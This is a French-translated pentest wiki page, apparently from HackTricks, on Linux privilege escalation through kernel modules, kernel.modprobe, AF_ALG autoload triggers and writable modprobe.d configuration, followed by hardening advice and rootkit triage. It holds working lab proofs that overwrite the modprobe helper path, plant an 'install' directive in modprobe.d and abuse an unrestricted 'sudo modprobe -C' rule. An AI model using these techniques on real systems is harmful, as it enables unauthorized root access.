# <span class="translation-source-anchor" id="kernel-modules-and-modprobe-abuse"></span>Modules du noyau et abus de modprobe

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="kernel-module-and-module-loading-misconfigurations"></span>Erreurs de configuration des modules du noyau et de leur chargement

La prise en charge des modules du noyau est un point à fort impact lors de l’examen d’une élévation de privilèges sous Linux. Ne considérez pas chaque message concernant un module non signé comme une vulnérabilité exploitable à lui seul, mais servez-vous-en pour répondre à des questions pratiques.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[8]](#references)[[9]](#references)[[10]](#references)</sup>

- L’utilisateur actuel peut-il charger des modules via `sudo`, des capacités ou un chemin d’assistance modifiable en écriture ?
- Le chargement de modules est-il toujours activé ?
- L’application des signatures des modules est-elle désactivée ?
- Les répertoires de modules, les fichiers de modules ou les chemins de configuration de `modprobe.d` sont-ils modifiables en écriture ?<sup>[[16]](#references)</sup>
- Peut-on lire les journaux du noyau pour confirmer ce qui s’est passé ?

Pour un triage rapide, commencez par les vérifications suivantes concernant l’état des modules, les signatures, la journalisation et l’arborescence des modules.<sup>[[1]](#references)[[2]](#references)[[6]](#references)[[8]](#references)</sup>

```bash
uname -a
uname -r
cat /proc/sys/kernel/modules_disabled 2>/dev/null
grep -Eo '(^| )module\.sig_enforce(=[^ ]*)?' /proc/cmdline 2>/dev/null
grep -E '^(CONFIG_STATIC_USERMODEHELPER|CONFIG_STATIC_USERMODEHELPER_PATH)=' "/boot/config-$(uname -r)" 2>/dev/null
grep -E '^(CONFIG_MODULE_SIG|CONFIG_MODULE_SIG_FORCE)=' "/boot/config-$(uname -r)" 2>/dev/null
cat /proc/sys/kernel/dmesg_restrict 2>/dev/null
dmesg 2>/dev/null | grep -Ei 'module|signature|taint|verification'
find /lib/modules/$(uname -r) -type d -writable -ls 2>/dev/null
find /lib/modules/$(uname -r) -type f -name '*.ko*' -writable -ls 2>/dev/null
```

Interpretation:

- `modules_disabled=1` signifie qu’il est impossible de charger ou de décharger des modules, et que la valeur ne peut pas être réinitialisée à `0` avant le redémarrage.<sup>[[1]](#references)</sup>
- `module.sig_enforce=1` sur la ligne de commande du noyau ou `CONFIG_MODULE_SIG_FORCE=y` exige que les modules soient signés de manière valide ; sinon, des modules non signés peuvent être chargés et marquer le noyau comme altéré.<sup>[[2]](#references)</sup>
- `dmesg_restrict=0` n’impose aucune restriction à `dmesg` ; lorsque cette valeur est `1`, l’accès nécessite `CAP_SYSLOG`.<sup>[[1]](#references)</sup>
- Les chemins modifiables en écriture sous `/lib/modules/$(uname -r)/` sont dangereux, car `modprobe` parcourt cette arborescence et les données de dépendances qu’elle contient lors du chargement des modules.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="loading-a-module-and-reading-kernel-output"></span>Chargement d’un module et lecture de la sortie du noyau

Si vous êtes légitimement autorisé à charger un module local, `insmod` insère exactement le fichier `.ko` que vous lui fournissez. La fonction d’initialisation du module s’exécute pendant son chargement, et les messages écrits avec `printk()` sont envoyés dans le tampon de journal du noyau, que l’on lit généralement avec `dmesg`.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)</sup>

Un processus d’examen minimal utilise `modinfo` pour inspecter les métadonnées, `insmod` et `rmmod` pour charger et supprimer un module, `lsmod` pour confirmer son état de chargement, et `dmesg` pour examiner les journaux du noyau.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
ls -l ./example.ko
modinfo ./example.ko 2>/dev/null
sudo insmod ./example.ko
lsmod | grep -i example
dmesg | tail -n 30
sudo rmmod example
dmesg | tail -n 30
```

Si `sudo -l` autorise `insmod`, `modprobe` ou un script enveloppe les utilisant, considérez cela comme critique : `sudo -l` répertorie les privilèges de l’utilisateur qui l’invoque, et le chargement d’un module du noyau nécessite `CAP_SYS_MODULE`. Consultez [Capacités Linux](../interesting-files-permissions/linux-capabilities.md#cap_sys_module) pour les chemins directs reposant sur les capacités.<sup>[[3]](#references)[[9]](#references)[[10]](#references)</sup>

```bash
sudo -l
sudo /sbin/insmod ./example.ko
```

### <span class="translation-source-anchor" id="sudo-allowed-insmod"></span>`insmod` autorisé par sudo

Une règle sudo autorisant un utilisateur à exécuter `insmod` n’est pas comparable à l’autorisation d’utiliser un utilitaire administratif ordinaire. Le code d’initialisation du module s’exécute lors de son insertion ; la question pratique de l’examen est donc de savoir si cet utilisateur peut choisir ou modifier le module chargé.<sup>[[3]](#references)</sup>

Le processus générique d’examen suivant répète les vérifications d’inspection, de chargement, d’état, de journalisation et de suppression pour un module candidat.<sup>[[4]](#references)[[6]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
sudo -l
ls -l ./candidate.ko
modinfo ./candidate.ko 2>/dev/null
sudo /sbin/insmod ./candidate.ko
lsmod | grep -i candidate
dmesg | tail -n 30
sudo /sbin/rmmod candidate
```

Si l’utilisateur peut fournir un fichier `.ko` arbitraire, cette règle doit être considérée comme permettant la compromission complète du système dans le cadre d’une évaluation autorisée. Une pratique opérationnelle plus sûre consiste à éviter de déléguer le chargement de modules via sudo ; si cela est inévitable, limitez précisément le chemin, le propriétaire, les permissions, la politique de signature et le processus de suppression.<sup>[[3]](#references)[[10]](#references)</sup>

Pour un modèle inoffensif de création de module dans un laboratoire contrôlé, un exemple minimal de source et de Makefile est présenté ci-dessous ; la forme `make -C /lib/modules/$(uname -r)/build M=$PWD` suit le processus kbuild documenté par le noyau pour les modules externes.<sup>[[5]](#references)[[7]](#references)</sup>

```c
#include <linux/module.h>
#include <linux/kernel.h>

static int __init demo_init(void) {
    printk(KERN_INFO "demo module loaded\n");
    return 0;
}

static void __exit demo_exit(void) {
    printk(KERN_INFO "demo module unloaded\n");
}

module_init(demo_init);
module_exit(demo_exit);
MODULE_LICENSE("GPL");
```

```makefile
obj-m += demo.o

all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

Effectuez la compilation et le chargement uniquement dans un laboratoire autorisé ; kbuild compile le module externe et les commandes de chargement et de suppression font appel aux interfaces des modules du noyau.<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[7]](#references)</sup>

```bash
make
sudo insmod demo.ko
dmesg | tail -n 20
sudo rmmod demo
```

### <span class="translation-source-anchor" id="kernelmodprobe--modprobe_path-abuse-checks"></span>Vérifications des abus de `kernel.modprobe` / `modprobe_path`

`kernel.modprobe` désigne l'auxiliaire en espace utilisateur que le noyau exécute pour les demandes de chargement automatique de modules ; ce paramètre sysctl agit sur le chargement automatique, et non sur l'insertion explicite de modules. Si un attaquant peut le remplacer par le chemin d'un exécutable modifiable et déclencher une demande de module, cet auxiliaire devient un vecteur d'exécution de code avec privilèges. Le définir sur une chaîne vide désactive les demandes de chargement automatique ; si `CONFIG_STATIC_USERMODEHELPER=y`, toute valeur non vide est remplacée par le chemin de l'auxiliaire statique intégré à la compilation.<sup>[[1]](#references)</sup>

Vérifiez le chemin actuel de l'auxiliaire via l'interface sysctl du noyau, puis inspectez le propriétaire et les permissions de la cible.<sup>[[1]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe 2>/dev/null
sysctl kernel.modprobe 2>/dev/null
ls -l "$(cat /proc/sys/kernel/modprobe 2>/dev/null)" 2>/dev/null
```

Vérifiez si le paramètre sysctl, les règles sudo déléguées ou les capacités de fichier peuvent être modifiés.<sup>[[1]](#references)[[9]](#references)[[10]](#references)[[15]](#references)</sup>

```bash
ls -l /proc/sys/kernel/modprobe
sudo -l | grep -E 'sysctl|tee|bash|sh|modprobe'
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_sys_module'
```

Le modèle suivant, réservé au laboratoire, modifie le chemin de l'auxiliaire et déclenche une demande documentée de chargement automatique de module ; utilisez-le uniquement sur un système isolé et autorisé.<sup>[[1]](#references)</sup>

Sur les noyaux Linux actuels, n'utilisez pas un exécutable inconnu comme déclencheur générique : le chargement automatique historique de modules pour les formats binaires personnalisés a été supprimé dans Linux 6.14, tandis que la documentation du noyau désigne un type de système de fichiers inconnu comme chemin de demande de chargement automatique de module.<sup>[[1]](#references)[[11]](#references)</sup>

```bash
# Example only: requires permission to write kernel.modprobe
printf '#!/bin/sh\nid > /tmp/modprobe-helper-ran\n' > /tmp/helper
chmod +x /tmp/helper
echo /tmp/helper | sudo tee /proc/sys/kernel/modprobe

# Trigger a documented module-autoload request (requires mount privilege)
sudo mount -t definitely-not-a-filesystem none /mnt 2>/dev/null || true
cat /tmp/modprobe-helper-ran 2>/dev/null
```

Sur les systèmes renforcés, cette opération devrait échouer si les permissions empêchent les utilisateurs non privilégiés d'écrire dans `kernel.modprobe`, si le chemin de l'auxiliaire n'est pas modifiable ou si le chargement automatique des modules est désactivé.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="unprivileged-af_alg-autoload-trigger"></span>Déclenchement du chargement automatique via AF_ALG sans privilèges

Le déclencheur de système de fichiers ci-dessus utilise `mount` avec des privilèges.<sup>[[1]](#references)</sup> Lorsque des sockets AF_ALG sont disponibles, un utilisateur non privilégié peut plutôt en associer un à un type délibérément inexistant.<sup>[[17]](#references)[[18]](#references)</sup> `alg_bind()` demande alors `algif-<type>` via `request_module()`, qui invoque l'auxiliaire de module configuré.<sup>[[17]](#references)[[18]](#references)[[19]](#references)</sup> Cela fonctionne toujours après la suppression, dans Linux 6.14, du chargement automatique historique des formats binaires inconnus lors du chargement automatique.<sup>[[11]](#references)[[17]](#references)</sup> L'échec de `bind()` est attendu, car le type n'existe pas ; vérifiez l'effet secondaire de l'auxiliaire plutôt que la valeur de retour du socket.<sup>[[17]](#references)[[18]](#references)</sup>

Dans un laboratoire autorisé, configurez d'abord l'auxiliaire contrôlé ou la règle `modprobe.d`, puis déclenchez une demande sans `sudo` ni `CAP_SYS_MODULE`.<sup>[[17]](#references)[[18]](#references)</sup> Python 3.6+ accepte un tuple de liaison AF_ALG `(type, name)`.<sup>[[20]](#references)</sup>

```bash
cat /proc/sys/kernel/modprobe
cat /proc/sys/crypto/af_alg_restrict 2>/dev/null
python3 - <<'PYCODE'
import socket
with socket.socket(socket.AF_ALG, socket.SOCK_SEQPACKET, 0) as s:
    try:
        s.bind(("htprobe", "unused"))
    except OSError as exc:
        print(f"bind returned: {exc}")
PYCODE
```

Cette méthode nécessite un socket AF_ALG utilisable et une valeur non vide pour `kernel.modprobe`.<sup>[[1]](#references)[[18]](#references)</sup> Sur les noyaux disposant de `/proc/sys/crypto/af_alg_restrict`, la valeur `2` désactive la création de sockets AF_ALG ; la valeur `1` restreint les algorithmes, mais n'empêche pas la demande portant sur le type manquant dans `alg_bind()`.<sup>[[18]](#references)[[21]](#references)</sup> Un LSM peut rejeter la demande de module avant l'invocation de l'auxiliaire.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="writable-modprobed-configuration-and-sudo-modprobe--c"></span>Configuration `modprobe.d` modifiable et `sudo modprobe -C`

Avant de résoudre un module, `modprobe` lit les fichiers `.conf` des répertoires de configuration tels que `/etc/modprobe.d`, `/run/modprobe.d`, `/usr/local/lib/modprobe.d`, `/usr/lib/modprobe.d` et `/lib/modprobe.d`, selon leur ordre de priorité. Un fichier portant le même nom dans un répertoire de priorité supérieure masque le fichier de priorité inférieure. Plus important encore, une directive `install <module> <command>` exécute une commande shell arbitraire **au lieu de** d'insérer ce module. Par conséquent, un chemin de configuration modifiable peut devenir un vecteur d'exécution différée de commandes avec les identifiants d'un utilisateur privilégié qui lancera ultérieurement `modprobe` ; l'application des signatures des modules du noyau n'authentifie pas cette commande en espace utilisateur.<sup>[[16]](#references)</sup>

Auditez les permissions des répertoires et des fichiers, puis examinez la configuration effective. `modprobe -n -v` permet d’examiner sans risque la résolution, car le mode simulation n’insère pas le module et n’exécute aucune commande `install`/`remove`. Préférez `modprobe -c` à l’ancienne syntaxe `--showconfig`, dont la documentation actuelle de kmod indique qu’elle sera supprimée après kmod 36.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
for d in /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d /usr/lib/modprobe.d /lib/modprobe.d; do
    [ -e "$d" ] || continue
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
done

grep -RHE '^[[:space:]]*(install|remove|alias|blacklist)[[:space:]]' \
  /etc/modprobe.d /run/modprobe.d /usr/local/lib/modprobe.d \
  /usr/lib/modprobe.d /lib/modprobe.d 2>/dev/null
modprobe -c 2>/dev/null | grep -E '^(install|remove|alias|blacklist)[[:space:]]'
modprobe -n -v <module_name>
```

Une règle sudo sans restriction pour `modprobe` est exploitable même si la vérification des signatures empêche le chargement de fichiers `.ko` arbitraires : `-C` sélectionne un répertoire de configuration contrôlé par l’attaquant, depuis lequel une commande `install` peut être exécutée par le processus lancé via sudo.<sup>[[8]](#references)[[16]](#references)</sup>

```bash
# Authorized lab proof for an unrestricted `sudo modprobe` rule
D="$(mktemp -d)"
printf '%s\n' 'install ht_probe /bin/sh -c "id > /tmp/ht-modprobe-id"' > "$D/00-ht.conf"
sudo /sbin/modprobe -C "$D" ht_probe
cat /tmp/ht-modprobe-id
```

Si un répertoire `modprobe.d` visible par l’auxiliaire du noyau est accessible en écriture, le même [déclencheur de chargement automatique AF_ALG](#unprivileged-af_alg-autoload-trigger) peut exécuter immédiatement une directive `install algif-htprobe`, sans attendre qu’un administrateur lance `modprobe`.<sup>[[16]](#references)[[18]](#references)[[19]](#references)</sup> Pour un laboratoire autorisé, placez une commande inoffensive qui crée un marqueur dans un fichier `.conf` accessible en écriture, vérifiez la résolution avec `modprobe -n -v algif-htprobe`, puis lancez le déclencheur ci-dessus.<sup>[[8]](#references)[[16]](#references)</sup> `modules_disabled=1` et l’application de la signature des modules empêchent l’insertion des modules, mais pas cette commande `install` exécutée en espace utilisateur ; une valeur vide pour `kernel.modprobe` ou le blocage de la voie AF_ALG empêche bien ce mécanisme de chargement automatique.<sup>[[1]](#references)[[2]](#references)[[16]](#references)[[18]](#references)[[19]](#references)</sup>

```bash
printf '%s\n' 'install algif-htprobe /bin/sh -c "id > /tmp/ht-modprobe-id"' > /etc/modprobe.d/zz-htprobe.conf
modprobe -n -v algif-htprobe
# Run the AF_ALG trigger above, then inspect /tmp/ht-modprobe-id.
```

Pour atténuer le risque, n’accordez pas via sudo un accès à `modprobe` sans restriction d’arguments, veillez à ce que tous les répertoires de configuration appartiennent à root et ne soient pas accessibles en écriture, et examinez les directives `install`/`remove` inattendues. Lorsqu’une procédure administrative de confiance doit contourner ces directives pour un module donné, `modprobe --ignore-install` les ignore pour le module indiqué, mais les dépendances peuvent avoir leurs propres commandes.<sup>[[8]](#references)[[16]](#references)</sup>

### <span class="translation-source-anchor" id="writable-libmodules-review"></span>Vérification des répertoires `/lib/modules` accessibles en écriture

Des répertoires de modules accessibles en écriture peuvent permettre le remplacement de modules, l’installation de modules malveillants ou l’exploitation du chargement automatique, selon la manière dont `modprobe` sera exécuté par la suite ; `modprobe` recherche dans `/lib/modules/$(uname -r)` et utilise les données de dépendances pour résoudre les modules.<sup>[[8]](#references)</sup>

Examinez les fichiers de modules accessibles en écriture ainsi que les métadonnées de dépendances et d’alias dans l’arborescence des modules de la version du noyau active.<sup>[[8]](#references)</sup>

```bash
KREL="$(uname -r)"
find "/lib/modules/$KREL" -type d -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f -name '*.ko*' -writable -ls 2>/dev/null
find "/lib/modules/$KREL" -type f \( -name 'modules.dep' -o -name 'modules.alias' -o -name 'modules.order' \) -writable -ls 2>/dev/null
```

Si vous trouvez du contenu de module accessible en écriture, examinez la résolution des dépendances par `modprobe` et les métadonnées de module rapportées par `modinfo`.<sup>[[8]](#references)[[12]](#references)</sup>

```bash
modprobe --show-depends <module_name> 2>/dev/null
modinfo <module_name> 2>/dev/null
grep -R "<module_name>" /lib/modules/$(uname -r)/modules.* 2>/dev/null
```

Recommandations défensives :

- Assurez-vous que `/lib/modules` appartient à `root:root` et n’est pas accessible en écriture aux utilisateurs.<sup>[[8]](#references)</sup>
- Définissez `kernel.modules_disabled=1` après le démarrage, lorsque cela est possible sur le plan opérationnel.<sup>[[1]](#references)</sup>
- Appliquez la signature des modules sur les systèmes qui nécessitent des modules chargeables.<sup>[[2]](#references)</sup>
- Surveillez les écritures dans `/proc/sys/kernel/modprobe`, `/lib/modules` et les répertoires de configuration `modprobe.d`, ainsi que l’exécution inattendue de `insmod`/`modprobe`.<sup>[[1]](#references)[[8]](#references)[[16]](#references)</sup>



## <span class="translation-source-anchor" id="module-based-rootkit-triage"></span>Triage des rootkits basés sur des modules

Un module malveillant peut détourner les appels système, les vues de VFS ou de `/proc`, les voies réseau ou les vérifications d’identifiants afin de masquer des processus et des fichiers, de rediriger le trafic ou d’intercepter des secrets. Il peut également se retirer de la liste des modules affichée par `lsmod`. La persistance peut reposer sur des alias ou des règles install de `modprobe.d`, `/etc/modules-load.d`, une unité systemd, le contenu de l’initramfs ou le remplacement d’un fichier `.ko` légitime. Un résultat normal de `lsmod` constitue un indice utile, mais une compromission au niveau du noyau peut rendre peu fiables les listes fournies par celui-ci. Recoupez les modules chargés, les fichiers sur disque, la configuration de démarrage, les journaux de chargement des modules et la télémétrie externe de confiance.

```bash
cat /proc/modules
lsmod
find /lib/modules/"$(uname -r)" -type f -name '*.ko*' -ls 2>/dev/null
grep -R -nE '^(install|softdep|blacklist|options) ' /etc/modprobe.d /run/modprobe.d /usr/lib/modprobe.d 2>/dev/null
find /etc/modules-load.d /usr/lib/modules-load.d -maxdepth 1 -type f -print 2>/dev/null
journalctl -k -b | grep -Ei 'module|taint|signature|lockdown'
cat /proc/sys/kernel/tainted
```

Vérifiez les noms de modules, les chemins, les dépendances, les signatures et les temps de chargement inattendus. Les messages de contamination du noyau et de modules non signés sont des pistes, pas la preuve d’un rootkit. Si vous soupçonnez un rootkit, recueillez des éléments à partir d’une image ou d’un environnement de récupération fiable avant de vous fier aux sorties du noyau en cours d’exécution. La page sur [l’évaluation des vulnérabilités du noyau](kernel-vulnerability-assessment.md) traite de la configuration et de l’exposition des diagnostics, notamment de tracefs et des objets BPF épinglés.



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Documentation de /proc/sys/kernel/ — Documentation du noyau Linux](https://docs.kernel.org/admin-guide/sysctl/kernel.html)
- [2] [Infrastructure de signature des modules du noyau — Documentation du noyau Linux](https://www.kernel.org/doc/html/latest/admin-guide/module-signing.html)
- [3] [init_module(2) — Page de manuel Linux](https://man7.org/linux/man-pages/man2/init_module.2.html)
- [4] [insmod(8) — Page de manuel Linux](https://man7.org/linux/man-pages/man8/insmod.8.html)
- [5] [Principes de base des pilotes — Documentation du noyau Linux](https://docs.kernel.org/driver-api/basics.html)
- [6] [Journalisation des messages avec printk — Documentation du noyau Linux](https://docs.kernel.org/core-api/printk-basics.html)
- [7] [Compilation de modules externes — Documentation du noyau Linux](https://docs.kernel.org/kbuild/modules.html)
- [8] [modprobe(8) — Page de manuel Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [9] [sudo(8) — Page de manuel Linux](https://man7.org/linux/man-pages/man8/sudo.8.html)
- [10] [capabilities(7) — Page de manuel Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [11] [Fusion de la balise « execve-v6.14-rc1 » — torvalds/linux](https://github.com/torvalds/linux/commit/fadc3ed9ce1cd9ecc5c8be8875f7ec11ab3a7ebe)
- [12] [modinfo(8) — Page de manuel Linux](https://man7.org/linux/man-pages/man8/modinfo.8.html)
- [13] [lsmod(8) — Page de manuel Linux](https://man7.org/linux/man-pages/man8/lsmod.8.html)
- [14] [rmmod(8) — Page de manuel Linux](https://man7.org/linux/man-pages/man8/rmmod.8.html)
- [15] [getcap(8) — Page de manuel Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [16] [modprobe.d(5) — Page de manuel Linux](https://man7.org/linux/man-pages/man5/modprobe.d.5.html)
- [17] [Faire revivre la technique modprobe_path : contourner le correctif search_binary_handler() — Theori](https://theori.io/blog/reviving-the-modprobe-path-technique-overcoming-search-binary-handler-patch)
- [18] [Liaison AF_ALG et demande de module — Code source du noyau Linux](https://github.com/torvalds/linux/blob/master/crypto/af_alg.c)
- [19] [Invocation de l’assistant de module — Code source du noyau Linux](https://github.com/torvalds/linux/blob/master/kernel/module/kmod.c)
- [20] [socket — Documentation Python](https://docs.python.org/3/library/socket.html)
- [21] [/proc/sys/crypto/ — Documentation du noyau Linux](https://docs.kernel.org/admin-guide/sysctl/crypto.html)
{{#include ../../banners/hacktricks-training.md}}
